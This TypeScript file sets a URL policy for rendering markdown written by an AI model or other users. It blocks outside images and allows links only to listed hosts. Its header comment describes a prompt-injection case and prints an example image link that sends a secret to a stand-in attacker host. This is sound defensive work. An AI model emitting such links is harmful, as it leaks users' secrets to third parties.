/**
 * URL policy for text written by an AI model or by another user (gap A7).
 *
 * Model output is untrusted (invariant I-6): a poisoned document can make the
 * model write `![x](https://evil.example/?d=<secret>)`, and the browser would
 * fetch that image with no click at all. So:
 *
 * - Images from markdown are never loaded unless they are same-origin paths.
 * - Links are clickable only when they are same-origin paths or point at a
 *   host on the allow-list below. Anything else is shown as plain text, so the
 *   user can still read and copy it, but nothing is fetched or opened for them.
 */

/** Hosts the app itself links to (GitHub repos and issues, Google Workspace). */
const ALLOWED_LINK_HOSTS: readonly string[] = [
  'github.com',
  'docs.google.com',
  'drive.google.com',
  'calendar.google.com',
  'meet.google.com',
  'mail.google.com',
]

/** A path on this site: starts with one slash, not two (`//host` is another site). */
export function isSameOriginPath(url: string): boolean {
  if (!url.startsWith('/') || url.startsWith('//')) return false
  // Backslashes are normalised to slashes by browsers: `/\evil.com` is another site.
  return !url.includes('\\')
}

function extraLinkHosts(): string[] {
  const raw = process.env.NEXT_PUBLIC_SAFE_LINK_HOSTS ?? ''
  return raw
    .split(',')
    .map((h) => h.trim().toLowerCase())
    .filter(Boolean)
}

/** True when a link may be rendered as a clickable anchor. */
export function isAllowedLink(url: string | undefined | null): boolean {
  if (!url) return false
  const trimmed = url.trim()
  if (isSameOriginPath(trimmed)) return true
  let parsed: URL
  try {
    parsed = new URL(trimmed)
  } catch {
    return false
  }
  if (parsed.protocol !== 'https:') return false
  if (parsed.username || parsed.password) return false
  const host = parsed.hostname.toLowerCase()
  const allowed = [...ALLOWED_LINK_HOSTS, ...extraLinkHosts()]
  return allowed.includes(host)
}

/** True when an image URL from markdown may be loaded. Same-origin paths only. */
export function isAllowedImage(url: string | undefined | null): boolean {
  if (!url) return false
  return isSameOriginPath(url.trim())
}
